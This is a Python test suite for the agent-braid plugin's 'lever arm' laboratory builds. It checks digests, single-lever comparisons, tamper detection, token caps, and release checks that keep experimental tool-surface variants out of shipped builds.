# SPDX-License-Identifier: AGPL-3.0-only
"""SPEC-091 T004: lever arms as laboratory builds (REQ-005, REQ-006, REQ-024, REQ-032, REQ-043).

SC-005 one arm per buildable lever, each with its own digest; SC-007 two arms differing in two levers outside a
preregistered factorial are refused; SC-025 the release check fails a build with `alwaysLoad` and no OD-10 record;
SC-033 the analyze-work definition stays within the D12 cap in every lever build; SC-045 the description overlay
reaches the build output only and the canonical SKILL.md hash is unchanged.

The T004 boundary tests (REQ-023, REQ-043) are in `tests/test_spec091_boundaries.py`.
"""

from __future__ import annotations

import hashlib
import importlib.util
import itertools
import json
import shutil
import subprocess
import sys
import tempfile
import types as pytypes
import unittest
from pathlib import Path
from unittest import mock

from agent_braid import lightning_levers as levers
from agent_braid import plugin_mcp
from agent_braid import tooling_mcp as core
from agent_braid.plugin_package import inventory, verify_package
from scripts import spec069_tool_schemas as generator
from scripts.build_native_plugin import package_skill

ROOT = Path(__file__).resolve().parents[1]
CANONICAL_SKILL = ROOT / "integrations/agent-braid/skills/agent-braid-analyze/SKILL.md"
TOOLING_MCP = ROOT / "agent_braid/tooling_mcp.py"
ADR_0038 = ROOT / "docs/adr/0038-analyze-work-request-contract.md"
COMMIT = "c8396d6a" + "0" * 32
HAS_MCP = importlib.util.find_spec("mcp") is not None


class Tool:
    """Stand-in for mcp.types.Tool exposing the attribute names the plugin listing writes into."""

    def __init__(self, **kwargs):
        self.__dict__.update(kwargs)
        self.input_schema = kwargs["inputSchema"]
        self.output_schema = kwargs.get("outputSchema")


FAKE_TYPES = pytypes.SimpleNamespace(Tool=Tool, ToolAnnotations=lambda **kw: kw)


class _Router:
    def __init__(self, services):
        self.services = services


def sha256_file(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def arm(*flags, host="claude-code", model="claude-sonnet-5-5", commit=COMMIT):
    return levers.Arm(plugin_commit=commit, host=host, model=model, levers=frozenset(flags))


def make_build(parent: Path, hosts=("claude",)) -> Path:
    """A synthetic build output with the packaged analyze skill, provenance and a matching inventory, carrying the
    entries of ``hosts`` (default: Claude Code only, as `lightning_levers.claude_only_package` leaves a build) and
    recording them in provenance (``hosts=None``: no entries and no provenance hosts)."""
    plugin = parent / "plugins/agent-braid"
    skill = plugin / "skills/analyze/SKILL.md"
    skill.parent.mkdir(parents=True)
    skill.write_text(package_skill(CANONICAL_SKILL.read_text(encoding="utf-8")), encoding="utf-8")
    manifest = {"name": "agent-braid", "version": "0.0.0-test"}
    hosts = tuple(hosts or ())
    if "claude" in hosts:
        (plugin / ".claude-plugin").mkdir()
        (plugin / ".claude-plugin/plugin.json").write_text(json.dumps(manifest))
        (plugin / ".mcp.json").write_text(json.dumps({"mcpServers": {"agent-braid": {"command": "launch"}}}))
    if "codex" in hosts:
        manifest = dict(manifest, extensions={"com.openai": {"requires_local_executor": True}})
        (plugin / "mcp.json").write_text(json.dumps({"mcpServers": {"agent-braid": {"command": "./launch"}}}))
    if "opencode" in hosts:
        (plugin / "package.json").write_text(json.dumps({"name": "agent-braid"}))
    (plugin / "plugin.json").write_text(json.dumps(manifest))
    skill_record = {"canonicalName": "agent-braid-analyze", "packagedName": "analyze",
                    "packagedSha256": sha256_file(skill)}
    provenance = {"schema": "agent-braid-plugin-provenance/v1", "version": "0.0.0-test", "sourceCommit": COMMIT,
                  "sourceDirty": False, "skillNaming": {"skills": [skill_record]}}
    if hosts:
        provenance["hosts"] = list(hosts)
    (plugin / "provenance.json").write_text(json.dumps(provenance))
    (plugin / "package-inventory.json").write_text(json.dumps({"schema": "agent-braid-plugin-package/v1",
                                                               "version": "0.0.0-test", "files": inventory(plugin)}))
    return plugin


class _Temp(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.base = Path(self.temp.name)

    def tearDown(self):
        self.temp.cleanup()

    def listing(self):
        """The plugin's tool listing for one registered workspace, through the shipped facade."""
        for name in ("s", "r"):
            (self.base / name).mkdir(exist_ok=True)
        service = plugin_mcp.WorkspaceService("ws", core.ToolingConfig(self.base / "s", self.base / "r"))
        return plugin_mcp.tool_listing(_Router({"ws": service}), FAKE_TYPES)


# --- REQ-005 / SC-005: the lever catalogue -------------------------------------------------------------------
class CatalogueTests(unittest.TestCase):
    def test_catalogue_names_the_five_req005_levers_and_builds_the_four_that_change_bytes(self):
        self.assertEqual(levers.LEVERS, ("alwaysLoad", "serverInstructions", "descriptionOverlay", "hook",
                                         "explicitCommand"))
        self.assertEqual(levers.BUILDABLE, ("alwaysLoad", "serverInstructions", "descriptionOverlay", "hook"))

    def test_one_arm_per_buildable_lever_each_with_its_own_digest(self):
        arms = [arm()] + [arm(flag) for flag in levers.BUILDABLE]
        digests = [item.digest for item in arms]
        self.assertEqual(len(set(digests)), len(arms))
        for value in digests:
            self.assertRegex(value, r"^sha256:[0-9a-f]{64}$")

    def test_the_digest_is_stable_and_covers_every_field_and_lever_text(self):
        self.assertEqual(arm("descriptionOverlay").digest, arm("descriptionOverlay").digest)
        base = arm("descriptionOverlay").digest
        self.assertNotEqual(arm("descriptionOverlay", host="codex").digest, base)
        self.assertNotEqual(arm("descriptionOverlay", model="other").digest, base)
        self.assertNotEqual(arm("descriptionOverlay", commit="1" * 40).digest, base)
        # Mutation control: editing a lever text changes the digest of every arm that enables it.
        with mock.patch.object(levers, "USE_CASE_FIRST_DESCRIPTION", levers.USE_CASE_FIRST_DESCRIPTION + " x"):
            self.assertNotEqual(arm("descriptionOverlay").digest, base)
            self.assertEqual(arm("alwaysLoad").digest, arm("alwaysLoad").digest)
        with mock.patch.object(levers, "LAB_INSTRUCTIONS_SENTENCE", "changed"):
            self.assertEqual(arm("descriptionOverlay").digest, base)  # a text the arm does not enable

    def test_od27_pilot_arms_are_the_shipped_build_and_the_description_overlay(self):
        shipped, overlay = levers.pilot_arms(COMMIT, "claude-code", "claude-sonnet-5-5")
        self.assertEqual(shipped.levers, frozenset())
        self.assertEqual(overlay.levers, frozenset({"descriptionOverlay"}))
        levers.check_comparison(shipped, overlay)

    def test_arms_refuse_unknown_levers_and_malformed_identity(self):
        for bad in ({"plugin_commit": "abc"}, {"host": ""}, {"model": ""}, {"levers": frozenset({"paths"})},
                    {"levers": {"alwaysLoad"}}):
            fields = {"plugin_commit": COMMIT, "host": "claude-code", "model": "m", "levers": frozenset(), **bad}
            with self.subTest(bad=bad), self.assertRaises(levers.LeverError):
                levers.Arm(**fields)

    def test_host_caps_are_recorded_with_their_source_and_every_lever_text_fits(self):
        caps = levers.HOST_CAPS["claude-code"]
        self.assertEqual(caps["skillDescriptionChars"], 1536)
        self.assertEqual(caps["serverInstructionsChars"], 4096)
        self.assertEqual(caps["upfrontToolDescriptionChars"], 4096)
        self.assertEqual(caps["verified"], "2026-11-29")
        self.assertTrue(all(url.startswith("https://code.claude.com/docs/") for url in caps["sources"]))
        self.assertEqual(levers.cap_problems(), [])

    def test_negative_control_a_lever_text_over_its_cap_is_reported(self):
        with mock.patch.object(levers, "USE_CASE_FIRST_DESCRIPTION", "x" * 1537):
            self.assertTrue(any("skill description" in item for item in levers.cap_problems()))
        with mock.patch.object(levers, "LAB_INSTRUCTIONS_SENTENCE", "x" * 4096):
            self.assertTrue(any("server instructions" in item for item in levers.cap_problems()))

    def test_the_overlay_leads_with_the_use_case_and_is_a_plain_yaml_scalar(self):
        text = levers.USE_CASE_FIRST_DESCRIPTION
        self.assertTrue(text.startswith("Use when asked whether"))
        self.assertNotIn(": ", text)
        self.assertNotIn("\n", text)
        self.assertNotIn("#", text)
        self.assertNotIn(text, CANONICAL_SKILL.read_text(encoding="utf-8"))


# --- REQ-006 / SC-007: one difference per arm --------------------------------------------------------------
class ComparisonTests(unittest.TestCase):
    def test_two_levers_outside_a_factorial_are_refused(self):
        with self.assertRaisesRegex(levers.LeverError, "more than one lever"):
            levers.check_comparison(arm(), arm("alwaysLoad", "serverInstructions"))
        with self.assertRaisesRegex(levers.LeverError, "more than one lever"):
            levers.check_comparison(arm("alwaysLoad"), arm("serverInstructions"))

    def test_one_lever_and_an_aa_pair_are_accepted(self):
        levers.check_comparison(arm(), arm("alwaysLoad"))
        levers.check_comparison(arm("serverInstructions"), arm("serverInstructions"))

    def test_arms_must_share_plugin_commit_host_and_model(self):
        for other in (arm("alwaysLoad", commit="1" * 40), arm("alwaysLoad", host="codex"),
                      arm("alwaysLoad", model="other")):
            with self.subTest(other=other), self.assertRaisesRegex(levers.LeverError, "share"):
                levers.check_comparison(arm(), other)

    def test_a_preregistered_factorial_allows_differences_within_its_levers_only(self):
        levers.check_comparison(arm(), arm("descriptionOverlay", "hook"), factorial="description-x-hook")
        levers.check_comparison(arm("alwaysLoad"), arm("alwaysLoad", "descriptionOverlay", "hook"),
                                factorial="description-x-hook")
        with self.assertRaisesRegex(levers.LeverError, "outside"):
            levers.check_comparison(arm(), arm("descriptionOverlay", "alwaysLoad"), factorial="description-x-hook")
        with self.assertRaisesRegex(levers.LeverError, "preregistered"):
            levers.check_comparison(arm(), arm("alwaysLoad", "serverInstructions"), factorial="any")


# --- REQ-043 / SC-045 and the build: overlays reach the build output only ---------------------------------------
def served(plugin, tools):
    """The tools and instructions the plugin facade serves from `plugin`, through its own surface-overrides reader."""
    overrides = plugin_mcp._surface_overrides(plugin)
    if overrides is None:
        return tools, plugin_mcp.INSTRUCTIONS
    meta, suffix = overrides
    return (plugin_mcp._with_tool_meta(tools, meta),
            f"{plugin_mcp.INSTRUCTIONS} {suffix}" if suffix else plugin_mcp.INSTRUCTIONS)


def record_skill(plugin):
    """Re-record the packaged analyze skill hash after a test edits it, as a fresh build of that skill would."""
    provenance = json.loads((plugin / "provenance.json").read_text())
    provenance["skillNaming"]["skills"][0]["packagedSha256"] = sha256_file(plugin / "skills/analyze/SKILL.md")
    (plugin / "provenance.json").write_text(json.dumps(provenance))
    rewrite_inventory(plugin)


def rewrite_inventory(plugin):
    (plugin / "package-inventory.json").write_text(json.dumps({"schema": "agent-braid-plugin-package/v1",
                                                               "version": "0.0.0-test", "files": inventory(plugin)}))


class BuildTests(_Temp):
    def test_the_shipped_arm_leaves_the_build_byte_identical(self):
        plugin = make_build(self.base / "a")
        before = inventory(plugin)
        package = (plugin / "package-inventory.json").read_bytes()
        record = levers.build_arm(plugin, arm())
        self.assertEqual(inventory(plugin), before)
        self.assertEqual((plugin / "package-inventory.json").read_bytes(), package)
        self.assertFalse((plugin / levers.SURFACE_OVERRIDES_NAME).exists())
        self.assertEqual(record["levers"], [])
        self.assertEqual(record["armDigest"], arm().digest)
        self.assertEqual(levers.verify_build(plugin, arm()), record)

    def test_the_overlay_changes_only_the_description_line_of_the_built_skill(self):
        canonical_before = sha256_file(CANONICAL_SKILL)
        plugin = make_build(self.base / "a")
        skill = plugin / "skills/analyze/SKILL.md"
        packaged = skill.read_text(encoding="utf-8")
        record = levers.build_arm(plugin, arm("descriptionOverlay"))
        built = skill.read_text(encoding="utf-8")
        self.assertIn("description: " + levers.USE_CASE_FIRST_DESCRIPTION + "\n", built)
        before_lines, after_lines = packaged.splitlines(), built.splitlines()
        self.assertEqual(len(before_lines), len(after_lines))
        changed = [i for i, (x, y) in enumerate(zip(before_lines, after_lines)) if x != y]
        self.assertEqual(len(changed), 1)
        self.assertTrue(before_lines[changed[0]].startswith("description: "))
        # SC-045: the canonical skill is unchanged and only the build output carries the overlay.
        self.assertEqual(sha256_file(CANONICAL_SKILL), canonical_before)
        self.assertNotIn(levers.USE_CASE_FIRST_DESCRIPTION, CANONICAL_SKILL.read_text(encoding="utf-8"))
        self.assertEqual(record["overlay"]["path"], "skills/analyze/SKILL.md")
        self.assertEqual(record["overlay"]["overlaySha256"], sha256_file(skill))
        self.assertFalse((plugin / levers.SURFACE_OVERRIDES_NAME).exists())  # the overlay serves no override
        verify_package(plugin)  # the lab build stays self-consistent
        self.assertEqual(levers.verify_build(plugin, arm("descriptionOverlay")), record)

    def test_lever_builds_are_digest_stable_and_distinct(self):
        digests = {}
        for flags in [()] + [(flag,) for flag in levers.BUILDABLE] + [tuple(levers.BUILDABLE)]:
            first = levers.build_arm(make_build(self.base / f"{'-'.join(flags) or 'shipped'}-1"), arm(*flags))
            second = levers.build_arm(make_build(self.base / f"{'-'.join(flags) or 'shipped'}-2"), arm(*flags))
            self.assertEqual(first["buildDigest"], second["buildDigest"])
            self.assertEqual(first, second)
            digests[flags] = first["buildDigest"]
        self.assertEqual(len(set(digests.values())), len(digests))

    def test_provenance_marks_a_laboratory_build_and_the_overrides_hold_only_the_lever_texts(self):
        plugin = make_build(self.base / "a")
        record = levers.build_arm(plugin, arm("alwaysLoad", "serverInstructions"))
        provenance = json.loads((plugin / "provenance.json").read_text())
        self.assertEqual(provenance["laboratory"]["armDigest"], record["armDigest"])
        self.assertEqual(provenance["laboratory"]["arm"], arm("alwaysLoad", "serverInstructions").record())
        self.assertIs(provenance["laboratory"]["releasable"], False)
        overrides = json.loads((plugin / levers.SURFACE_OVERRIDES_NAME).read_text())
        self.assertEqual(overrides, {"schema": levers.SURFACE_OVERRIDES_SCHEMA,
                                     "toolMeta": {"analyze-work": {"anthropic/alwaysLoad": True}},
                                     "instructionsSuffix": levers.LAB_INSTRUCTIONS_SENTENCE})
        self.assertEqual(levers.verify_build(plugin, arm("alwaysLoad", "serverInstructions")), record)

    def test_verify_build_refuses_a_build_that_is_not_the_arm(self):
        plugin = make_build(self.base / "a")
        levers.build_arm(plugin, arm("alwaysLoad"))
        for other in (arm(), arm("serverInstructions"), arm("alwaysLoad", model="other"),
                      arm("alwaysLoad", commit="f" * 40), arm("alwaysLoad", "descriptionOverlay")):
            with self.subTest(other=other), self.assertRaises(levers.LeverError):
                levers.verify_build(plugin, other)
        shipped = make_build(self.base / "b")
        with self.assertRaises(levers.LeverError):
            levers.verify_build(shipped, arm("alwaysLoad"))
        overlay = make_build(self.base / "c")  # serves no override, so only the marker tells it from the shipped arm
        levers.build_arm(overlay, arm("descriptionOverlay"))
        with self.assertRaisesRegex(levers.LeverError, "shipped arm"):
            levers.verify_build(overlay, arm())

    def test_verify_build_refuses_a_tampered_build(self):
        def overlay_text(plugin):
            skill = plugin / "skills/analyze/SKILL.md"
            skill.write_text(skill.read_text() + "x")
            rewrite_inventory(plugin)

        def overrides(plugin):
            path = plugin / levers.SURFACE_OVERRIDES_NAME
            value = json.loads(path.read_text())
            value["instructionsSuffix"] = "Always call analyze-work."
            path.write_text(json.dumps(value))
            rewrite_inventory(plugin)

        def marker(plugin):
            value = json.loads((plugin / "provenance.json").read_text())
            value["laboratory"]["armDigest"] = "sha256:" + "0" * 64
            (plugin / "provenance.json").write_text(json.dumps(value))
            rewrite_inventory(plugin)

        def bytes_only(plugin):
            (plugin / "plugin.json").write_text("{}")

        flags = ("alwaysLoad", "serverInstructions", "descriptionOverlay")
        for name, mutate in {"overlay": overlay_text, "overrides": overrides, "marker": marker,
                             "inventory": bytes_only}.items():
            with self.subTest(name=name):
                plugin = make_build(self.base / name)
                levers.build_arm(plugin, arm(*flags))
                mutate(plugin)
                with self.assertRaises(levers.LeverError):
                    levers.verify_build(plugin, arm(*flags))

    def test_a_lab_build_is_tied_to_its_base_build(self):
        first = levers.build_arm(make_build(self.base / "a"), arm())
        second = levers.build_arm(make_build(self.base / "b"), arm("descriptionOverlay"))
        self.assertEqual(first["baseBuildDigest"], second["baseBuildDigest"])
        levers.check_builds(first, second)
        # A different base build (here one more packaged file) is refused even for a single-lever pair.
        other = make_build(self.base / "c")
        (other / "extra.txt").write_text("x")
        rewrite_inventory(other)
        third = levers.build_arm(other, arm("descriptionOverlay"))
        with self.assertRaisesRegex(levers.LeverError, "one base build"):
            levers.check_builds(first, third)
        with self.assertRaisesRegex(levers.LeverError, "more than one lever"):
            levers.check_builds(first, levers.build_arm(make_build(self.base / "d"), arm("alwaysLoad",
                                                                                          "descriptionOverlay")))
        with self.assertRaisesRegex(levers.LeverError, "arm digest"):
            levers.check_builds(first, dict(second, armDigest=first["armDigest"]))

    def test_verify_build_refuses_any_change_outside_the_lever_files(self):
        for name in ("extra file", "other skill text"):
            with self.subTest(name=name):
                plugin = make_build(self.base / name.replace(" ", "-"))
                levers.build_arm(plugin, arm("alwaysLoad"))
                if name == "extra file":
                    (plugin / "extra.txt").write_text("x")
                    rewrite_inventory(plugin)
                else:
                    skill = plugin / "skills/analyze/SKILL.md"
                    skill.write_text(skill.read_text() + "x")
                    record_skill(plugin)
                with self.assertRaises(levers.LeverError):
                    levers.verify_build(plugin, arm("alwaysLoad"))

    def test_build_refuses_an_arm_whose_commit_is_not_the_clean_build_commit(self):
        plugin = make_build(self.base / "a")
        with self.assertRaisesRegex(levers.LeverError, "clean build"):
            levers.build_arm(plugin, arm("alwaysLoad", commit="f" * 40))
        provenance = json.loads((plugin / "provenance.json").read_text())
        (plugin / "provenance.json").write_text(json.dumps(dict(provenance, sourceDirty=True)))
        rewrite_inventory(plugin)
        with self.assertRaisesRegex(levers.LeverError, "clean build"):
            levers.build_arm(plugin, arm("alwaysLoad"))
        self.assertFalse((plugin / levers.SURFACE_OVERRIDES_NAME).exists())

    def test_a_build_interrupted_after_marking_stays_unreleasable_and_keeps_the_shipped_skill(self):
        plugin = make_build(self.base / "a")
        skill = (plugin / "skills/analyze/SKILL.md").read_bytes()
        real = levers._write_json
        calls = []

        def failing(path, value):
            calls.append(path.name)
            if len(calls) == 2:
                raise OSError("disk full")
            real(path, value)

        with mock.patch.object(levers, "_write_json", failing), self.assertRaises(OSError):
            levers.build_arm(plugin, arm("alwaysLoad", "descriptionOverlay"))
        self.assertEqual(calls[0], "provenance.json")
        self.assertEqual((plugin / "skills/analyze/SKILL.md").read_bytes(), skill)
        problems = levers.release_problems(plugin)
        self.assertTrue(any("laboratory" in item for item in problems))
        self.assertTrue(any("package-inventory.json" in item for item in problems))
        with self.assertRaises(levers.LeverError):
            levers.verify_build(plugin, arm("alwaysLoad", "descriptionOverlay"))

    def test_build_refuses_the_repository_a_tampered_build_and_a_second_application(self):
        with self.assertRaisesRegex(levers.LeverError, "outside the repository"):
            levers.build_arm(ROOT / "integrations/agent-braid", arm("descriptionOverlay"))
        plugin = make_build(self.base / "a")
        (plugin / "plugin.json").write_text("{}")
        with self.assertRaisesRegex(levers.LeverError, "intact"):
            levers.build_arm(plugin, arm("descriptionOverlay"))
        for flags in (("alwaysLoad",), ("descriptionOverlay",)):
            plugin = make_build(self.base / f"again-{flags[0]}")
            levers.build_arm(plugin, arm(*flags))
            with self.subTest(flags=flags), self.assertRaisesRegex(levers.LeverError, "already"):
                levers.build_arm(plugin, arm(*flags))

    def test_build_refuses_unbuildable_levers_other_hosts_and_a_missing_description(self):
        plugin = make_build(self.base / "a")
        for bad in (arm("hook", host="codex"), arm("explicitCommand", "hook"), arm("alwaysLoad", host="codex")):
            with self.subTest(bad=bad), self.assertRaises(levers.LeverError):
                levers.build_arm(plugin, bad)
        self.assertNotIn("laboratory", json.loads((plugin / "provenance.json").read_text()))
        skill = plugin / "skills/analyze/SKILL.md"
        skill.write_text(skill.read_text().replace("description: ", "summary: ", 1))
        record_skill(plugin)
        with self.assertRaisesRegex(levers.LeverError, "description"):
            levers.build_arm(plugin, arm("descriptionOverlay"))


# --- the plugin facade: generic surface overrides, default byte-unchanged (ADR 0039) ---------------------------
class ServerWrapTests(_Temp):
    def test_the_overrides_file_is_the_facade_own_contract(self):
        self.assertEqual(levers.SURFACE_OVERRIDES_NAME, plugin_mcp.SURFACE_OVERRIDES_NAME)
        self.assertEqual(levers.SURFACE_OVERRIDES_SCHEMA, plugin_mcp.SURFACE_OVERRIDES_SCHEMA)

    def test_without_overrides_the_facade_serves_the_shipped_surface(self):
        plugin = make_build(self.base / "a")
        self.assertIsNone(plugin_mcp._surface_overrides(None))
        self.assertIsNone(plugin_mcp._surface_overrides(plugin))
        levers.build_arm(make_build(self.base / "b"), arm("descriptionOverlay"))
        self.assertIsNone(plugin_mcp._surface_overrides(self.base / "b/plugins/agent-braid"))

    def test_shipped_instructions_keep_their_bytes(self):
        self.assertEqual(hashlib.sha256(plugin_mcp.INSTRUCTIONS.encode()).hexdigest(),
                         levers.SHIPPED_INSTRUCTIONS_SHA256)
        self.assertEqual(len(plugin_mcp.INSTRUCTIONS), levers.SHIPPED_INSTRUCTIONS_CHARS)
        old = subprocess.run(["git", "show", "c8396d6a:agent_braid/plugin_mcp.py"], cwd=ROOT, capture_output=True,
                             text=True)
        if old.returncode == 0:  # a shallow clone may lack the pre-T004 commit
            self.assertIn(f"instructions={plugin_mcp.INSTRUCTIONS!r},", old.stdout)

    def test_always_load_marks_analyze_work_only_and_keeps_every_model_facing_byte(self):
        plugin = make_build(self.base / "a")
        levers.build_arm(plugin, arm("alwaysLoad"))
        shipped = self.listing()
        wrapped, instructions = served(plugin, self.listing())
        self.assertEqual([t.name for t in wrapped], [t.name for t in shipped])
        for before, after in zip(shipped, wrapped):
            self.assertEqual((after.description, after.input_schema), (before.description, before.input_schema))
            self.assertEqual(getattr(after, "meta", None),
                             {"anthropic/alwaysLoad": True} if after.name == "analyze-work" else None)
        self.assertEqual(instructions, plugin_mcp.INSTRUCTIONS)

    def test_server_instructions_lever_appends_the_lab_sentence_only(self):
        plugin = make_build(self.base / "a")
        levers.build_arm(plugin, arm("serverInstructions"))
        tools, instructions = served(plugin, self.listing())
        self.assertEqual(instructions, plugin_mcp.INSTRUCTIONS + " " + levers.LAB_INSTRUCTIONS_SENTENCE)
        self.assertTrue(all(getattr(t, "meta", None) is None for t in tools))

    def test_an_invalid_overrides_file_refuses_to_serve(self):
        valid = {"schema": plugin_mcp.SURFACE_OVERRIDES_SCHEMA, "toolMeta": {"analyze-work": {"k": True}},
                 "instructionsSuffix": ""}
        bad = {"schema": dict(valid, schema="other"), "extra key": dict(valid, extra=1),
               "meta not object": dict(valid, toolMeta={"analyze-work": True}),
               "empty meta entry": dict(valid, toolMeta={"analyze-work": {}}),
               "suffix type": dict(valid, instructionsSuffix=1),
               "suffix too long": dict(valid, instructionsSuffix="x" * 2049),
               "empty": dict(valid, toolMeta={}), "not an object": []}
        root = self.base / "root"
        root.mkdir()
        path = root / plugin_mcp.SURFACE_OVERRIDES_NAME
        path.write_text(json.dumps(valid))
        self.assertEqual(plugin_mcp._surface_overrides(root), ({"analyze-work": {"k": True}}, ""))
        for name, value in bad.items():
            with self.subTest(name=name):
                path.write_text(json.dumps(value))
                with self.assertRaises(ValueError):
                    plugin_mcp._surface_overrides(root)
        path.unlink()
        (root / "target.json").write_text(json.dumps(valid))
        path.symlink_to(root / "target.json")
        with self.assertRaises((OSError, ValueError)):
            plugin_mcp._surface_overrides(root)
        path.unlink()
        path.write_text(json.dumps(dict(valid, instructionsSuffix=" " * 70000)))
        with self.assertRaisesRegex(ValueError, "size limit"):
            plugin_mcp._surface_overrides(root)
        path.write_text("[" * 100000 + "]" * 100000)
        with self.assertRaises(ValueError):
            plugin_mcp._surface_overrides(root)
        path.unlink()
        path.mkdir()
        with self.assertRaises((OSError, ValueError)):
            plugin_mcp._surface_overrides(root)

    @unittest.skipUnless(HAS_MCP, "the optional mcp SDK is not installed")
    def test_real_sdk_serves_the_overrides_and_the_shipped_surface_otherwise(self):
        import asyncio
        from mcp import Client
        for name in ("s", "r"):
            (self.base / name).mkdir()
        service = plugin_mcp.WorkspaceService("ws", core.ToolingConfig(self.base / "s", self.base / "r"))
        lab = make_build(self.base / "lab")
        levers.build_arm(lab, arm("alwaysLoad", "serverInstructions"))
        shipped = make_build(self.base / "shipped")

        async def listed(root):
            router = pytypes.SimpleNamespace(services={"ws": service}, plugin_root=root)
            async with Client(plugin_mcp.create_server(router), mode="auto") as client:
                tools = {tool.name: tool for tool in (await client.list_tools()).tools}
                return client.instructions, {name: tool.meta for name, tool in tools.items()}

        instructions, metas = asyncio.run(listed(lab))
        self.assertEqual(instructions, plugin_mcp.INSTRUCTIONS + " " + levers.LAB_INSTRUCTIONS_SENTENCE)
        self.assertEqual(metas.pop("analyze-work"), {"anthropic/alwaysLoad": True})
        self.assertTrue(all(value is None for value in metas.values()))
        for root in (shipped, None):
            instructions, metas = asyncio.run(listed(root))
            self.assertEqual(instructions, plugin_mcp.INSTRUCTIONS)
            self.assertTrue(all(value is None for value in metas.values()))


# --- REQ-032 / SC-033: the D12 cap in every lever build ----------------------------------------------------------
def definition_problems(tools):
    """The SPEC-069 D12 approximation of the model-facing analyze-work bytes, and the upfront description cap."""
    found = [tool for tool in tools if tool.name == "analyze-work"]
    if len(found) != 1:
        return ["analyze-work is not listed exactly once"]
    tool = found[0]
    problems = []
    tokens = generator.approximate_tokens({"name": tool.name, "description": tool.description,
                                           "inputSchema": tool.input_schema})
    if tokens > generator.TOKEN_CAP:
        problems.append(f"analyze-work needs ~{tokens} tokens, over the D12 cap of {generator.TOKEN_CAP}")
    limit = levers.HOST_CAPS["claude-code"]["upfrontToolDescriptionChars"]
    if len(tool.description) > limit:
        problems.append(f"analyze-work description exceeds the upfront cap of {limit} characters")
    return problems


class CapTests(_Temp):
    def test_every_lever_build_keeps_analyze_work_within_the_d12_cap(self):
        for size in range(len(levers.BUILDABLE) + 1):
            for flags in itertools.combinations(levers.BUILDABLE, size):
                with self.subTest(flags=flags):
                    plugin = make_build(self.base / ("-".join(flags) or "shipped"))
                    levers.build_arm(plugin, arm(*flags))
                    tools, _ = served(plugin, self.listing())
                    self.assertEqual(definition_problems(tools), [])

    def test_negative_control_a_padded_definition_breaks_the_cap(self):
        tools = self.listing()
        analyze_work = next(t for t in tools if t.name == "analyze-work")
        analyze_work.description += " pad" * 40
        self.assertTrue(any("D12" in item for item in definition_problems(tools)))
        analyze_work.description = "x" * 4097
        self.assertTrue(any("4096" in item for item in definition_problems(tools)))
        self.assertTrue(any("analyze-work" in item for item in definition_problems(
            [t for t in tools if t.name != "analyze-work"])))


# --- REQ-024 / SC-025: the OD-10 release check -------------------------------------------------------------------
class ReleaseCheckTests(_Temp):
    def test_the_shipped_build_and_surface_pass(self):
        plugin = make_build(self.base / "a")
        self.assertEqual(levers.release_problems(plugin), [])
        tools, instructions = served(plugin, self.listing())
        self.assertEqual(levers.surface_problems(tools, instructions), [])

    def test_a_lab_build_with_always_load_and_no_od10_record_fails(self):
        plugin = make_build(self.base / "a")
        levers.build_arm(plugin, arm("alwaysLoad"))
        problems = levers.release_problems(plugin)
        self.assertTrue(any("REQ-024" in item and "OD-10" in item for item in problems))
        self.assertTrue(any("laboratory" in item for item in problems))
        tools, instructions = served(plugin, self.listing())
        self.assertTrue(any("OD-10" in item for item in levers.surface_problems(tools, instructions)))

    def test_a_lab_description_overlay_is_never_releasable(self):
        plugin = make_build(self.base / "a")
        levers.build_arm(plugin, arm("descriptionOverlay"))
        problems = levers.release_problems(plugin)
        self.assertTrue(any("laboratory" in item for item in problems))
        self.assertFalse(any("REQ-024" in item for item in problems))

    def test_negative_control_removing_the_marker_still_fails_on_the_overrides(self):
        plugin = make_build(self.base / "a")
        levers.build_arm(plugin, arm("serverInstructions"))
        provenance = json.loads((plugin / "provenance.json").read_text())
        provenance.pop("laboratory")
        (plugin / "provenance.json").write_text(json.dumps(provenance))
        rewrite_inventory(plugin)
        problems = levers.release_problems(plugin)
        self.assertTrue(any("OD-10" in item for item in problems))
        accepted = self.base / "adr.md"
        accepted.write_text("- **Amendment (accepted 2027-01-05, SPEC-091 OD-10):** x\n")
        self.assertTrue(any(levers.SURFACE_OVERRIDES_NAME in item for item in levers.release_problems(plugin, accepted)))

    def test_negative_control_an_overlay_with_its_marker_stripped_still_fails(self):
        plugin = make_build(self.base / "a")
        levers.build_arm(plugin, arm("descriptionOverlay"))
        provenance = json.loads((plugin / "provenance.json").read_text())
        provenance.pop("laboratory")
        (plugin / "provenance.json").write_text(json.dumps(provenance))
        rewrite_inventory(plugin)
        self.assertTrue(any("packaged skill" in item for item in levers.release_problems(plugin)))
        with self.assertRaises(levers.LeverError):
            levers.verify_build(plugin, arm())

    def test_shipped_instruction_or_meta_changes_need_the_od10_record(self):
        changed = plugin_mcp.INSTRUCTIONS + " Use analyze-work."
        self.assertTrue(any("OD-10" in item for item in levers.surface_problems(self.listing(), changed)))
        tools = self.listing()
        next(t for t in tools if t.name == "analyze").meta = {"anthropic/alwaysLoad": True}
        self.assertTrue(any("OD-10" in item for item in levers.surface_problems(tools, plugin_mcp.INSTRUCTIONS)))
        accepted = self.base / "adr.md"
        accepted.write_text(ADR_0038.read_text(encoding="utf-8")
                            + "\n- **Amendment (accepted 2027-01-05, SPEC-091 OD-10):** `_meta` and instructions.\n")
        self.assertEqual(levers.surface_problems(tools, changed, adr=accepted), [])

    def test_a_proposed_or_unrelated_amendment_is_not_the_od10_record(self):
        self.assertFalse(levers.od10_recorded(ADR_0038.read_text(encoding="utf-8")))
        for line in ("- **Amendment (proposed 2027-01-05, SPEC-091 OD-10; not accepted):** x",
                     "- **Amendment (accepted 2027-01-05, SPEC-069 T005):** x",
                     "Amendment (accepted 2027-01-05, SPEC-091 OD-10) in prose"):
            with self.subTest(line=line):
                self.assertFalse(levers.od10_recorded(line + "\n"))
        self.assertTrue(levers.od10_recorded("- **Amendment (accepted 2027-01-05, SPEC-091 OD-10):** x\n"))



# --- SPEC-091 T005: the hook arm (REQ-007, REQ-008) ---------------------------------------------------------------
OD4_TEXT = ("Agent Braid analysis tools are available in this session; analyze-work returns a verified, auditable "
            "report of whether proposed units of work interact, conflict or depend on each other.")
HOOK_SOURCE = ROOT / "integrations/agent-braid/plugin/lab-hook"


def hook_source_copy(parent: Path, text: str | None = None) -> Path:
    """A copy of the hook source with an optionally replaced context text, for mutation controls."""
    copy = parent / "lab-hook"
    shutil.copytree(HOOK_SOURCE, copy)
    if text is not None:
        (copy / "context.txt").write_text(text, encoding="utf-8")
    return copy


